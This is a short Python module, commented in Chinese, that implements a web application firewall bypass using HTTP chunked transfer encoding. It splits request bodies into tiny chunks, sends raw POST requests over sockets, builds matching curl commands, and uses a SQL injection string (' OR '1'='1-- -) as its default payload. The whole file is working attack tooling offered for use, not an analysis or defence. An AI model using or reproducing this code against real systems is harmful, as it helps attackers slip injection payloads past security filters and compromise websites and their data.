"""chunked_bypass.py - 分块传输编码绕过（Chunked Transfer Encoding）

原理：
  HTTP/1.1 支持 `Transfer-Encoding: chunked`，请求体按块发送。
  很多 WAF 只检查完整 body，或无法正确重组分块数据，
  把恶意 payload 拆分到多个 chunk（甚至每个字符一个 chunk）可绕过。

本模块生成：
  1. 分块请求体的原始字节
  2. 可 curl 直接使用的命令
  3. 纯 Python 发送分块请求的函数（urllib 不支持，需用 socket/http.client）
"""
from __future__ import annotations

import socket
import ssl
from typing import List, Dict, Optional


def chunked_body(data: bytes, chunk_size: int = 1) -> bytes:
    """把数据按 chunk_size 切分成 chunked 编码的请求体。

    格式：每个 chunk = hex(长度)\r\n + 数据 + \r\n，最后 0\r\n\r\n 结束。
    """
    out = bytearray()
    for i in range(0, len(data), chunk_size):
        chunk = data[i:i + chunk_size]
        out += f"{len(chunk):X}\r\n".encode()
        out += chunk + b"\r\n"
    out += b"0\r\n\r\n"
    return bytes(out)


def chunked_request(
    host: str,
    path: str,
    body: bytes,
    chunk_size: int = 1,
    port: int = 80,
    use_ssl: bool = False,
    extra_headers: Optional[Dict] = None,
    timeout: int = 10,
) -> bytes:
    """发送一个 chunked 编码的 HTTP POST 请求，返回原始响应。"""
    headers = {
        "Host": host,
        "User-Agent": "Mozilla/5.0",
        "Content-Type": "application/x-www-form-urlencoded",
        "Transfer-Encoding": "chunked",
        "Connection": "close",
    }
    if extra_headers:
        headers.update(extra_headers)

    header_block = f"POST {path} HTTP/1.1\r\n"
    header_block += "".join(f"{k}: {v}\r\n" for k, v in headers.items())
    header_block += "\r\n"

    payload = header_block.encode() + chunked_body(body, chunk_size)

    s = socket.create_connection((host, port), timeout=timeout)
    if use_ssl:
        ctx = ssl.create_default_context()
        s = ctx.wrap_socket(s, server_hostname=host)

    s.sendall(payload)
    resp = b""
    try:
        while True:
            part = s.recv(4096)
            if not part:
                break
            resp += part
    finally:
        s.close()
    return resp


def curl_chunked_command(url: str, data: str, chunk_size: int = 1) -> str:
    """生成 curl 分块传输命令（--data-binary + 手动 chunk 较复杂，用 --data-raw 简化）。

    实际 curl 分块可用：printf 分块字符串 | curl -H "Transfer-Encoding: chunked" --data-binary @-
    """
    return (
        f'printf "{chunked_body(data.encode(), chunk_size).decode("latin1")}" | '
        f'curl -s -X POST -H "Transfer-Encoding: chunked" '
        f'-H "Content-Type: application/x-www-form-urlencoded" '
        f'--data-binary @- "{url}"'
    )


def build_chunked_payloads(payload: str = "' OR '1'='1-- -", chunk_sizes=(1, 2, 4, 8, 16)) -> List[Dict]:
    """生成不同 chunk 大小的分块 payload 示例。"""
    result = []
    for cs in chunk_sizes:
        body = f"id=1&name={payload}".encode()
        result.append({
            "technique": "chunked",
            "name": f"chunk_size_{cs}",
            "description": f"分块传输，每块 {cs} 字节",
            "chunk_size": cs,
            "raw_body": chunked_body(body, cs).hex(),
        })
    return result


if __name__ == "__main__":
    demo = chunked_body(b"id=1&name=' OR '1'='1-- -", 8)
    print(demo.decode("latin1"))
